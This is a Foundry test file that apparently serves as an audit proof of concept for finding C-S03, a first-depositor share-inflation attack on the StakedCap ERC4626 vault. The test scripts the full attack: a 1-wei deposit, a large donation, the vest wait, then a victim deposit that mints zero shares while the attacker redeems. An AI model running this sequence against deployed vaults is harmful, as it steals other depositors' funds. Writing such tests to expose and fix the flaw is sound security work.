// SPDX-License-Identifier: BUSL-1.1
pragma solidity ^0.8.28;

import { Test } from "forge-std/Test.sol";
import { console } from "forge-std/console.sol";
import { ERC1967Proxy } from "@openzeppelin/contracts/proxy/ERC1967/ERC1967Proxy.sol";
import { StakedCap } from "../../../contracts/token/StakedCap.sol";
import { MockAccessControl } from "../../mocks/MockAccessControl.sol";
import { MockERC20 } from "../../mocks/MockERC20.sol";

contract C_MiscTest is Test {
    MockAccessControl ac;

    function setUp() public {
        vm.warp(1_700_000_000);
        ac = new MockAccessControl();
    }

    // C-S03: StakedCap (stcUSD) first-depositor inflation: 1 wei deposit + donation + notify; after the
    // 24h vest a victim deposit smaller than the donation mints 0 shares (OZ ERC4626 does not revert).
    function test_C03_stakedCap_inflationVictimGetsZeroShares() public {
        MockERC20 cap = new MockERC20("cUSD", "cUSD", 18);
        StakedCap s = StakedCap(
            address(
                new ERC1967Proxy(
                    address(new StakedCap()), abi.encodeCall(StakedCap.initialize, (address(ac), address(cap), 1 days))
                )
            )
        );
        address att = makeAddr("att");
        address vic = makeAddr("vic");
        cap.mint(att, 1000e18 + 1);
        vm.startPrank(att);
        cap.approve(address(s), 1);
        s.deposit(1, att);
        cap.transfer(address(s), 1000e18);
        s.notify();
        vm.stopPrank();
        vm.warp(block.timestamp + 1 days);
        cap.mint(vic, 400e18);
        vm.startPrank(vic);
        cap.approve(address(s), 400e18);
        uint256 shares = s.deposit(400e18, vic);
        vm.stopPrank();
        assertEq(shares, 0, "victim minted zero shares");
        assertEq(s.balanceOf(vic), 0);
        vm.prank(att);
        uint256 out = s.redeem(1, att, att);
        console.log("attacker out:", out);
        console.log("victim lost:", uint256(400e18));
    }
}
